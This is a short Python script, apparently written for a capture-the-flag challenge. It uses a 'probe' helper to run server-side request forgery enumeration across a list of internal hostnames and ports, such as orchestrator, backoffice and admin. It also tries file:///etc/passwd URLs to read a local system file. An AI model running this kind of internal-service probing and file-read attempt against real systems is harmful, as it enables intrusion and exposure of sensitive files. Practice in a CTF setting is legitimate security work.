import sys,time,json
sys.path.insert(0,'/home/thinh/ctf/bypassctf/scratch/72')
from probe_client import probe
urls = [
 "http://nonexistent-host-xyz:1234/",
 "http://orchestrator:9000/health",
 "http://orchestrator:9001/",
 "http://orchestrator:8080/",
 "http://orchestrator:8000/",
 "http://orchestrator:3000/",
 "http://orchestrator/",
 "http://backoffice:9000/",
 "http://backoffice:3000/",
 "http://backoffice:8080/",
 "http://backoffice/",
 "http://back-office:8080/",
 "http://room:8080/",
 "http://decision-room:8080/",
 "http://warroom:8080/",
 "http://boardroom:8080/",
 "http://control-room:8080/",
 "http://internal:8080/",
 "http://staff:8080/",
 "http://admin:8080/",
 "http://portal:8080/",
 "http://renderer:9000/health",
 "http://worker:9000/health",
 "http://continuum-orchestrator:9000/health",
 "http://continuum-backoffice:8080/",
 "http://file:///etc/passwd",
 "file:///etc/passwd",
]
for u in urls:
    st, body = probe(u)
    print(f"URL {u:45} -> {st} {body[:250]!r}", flush=True)
    time.sleep(0.6)
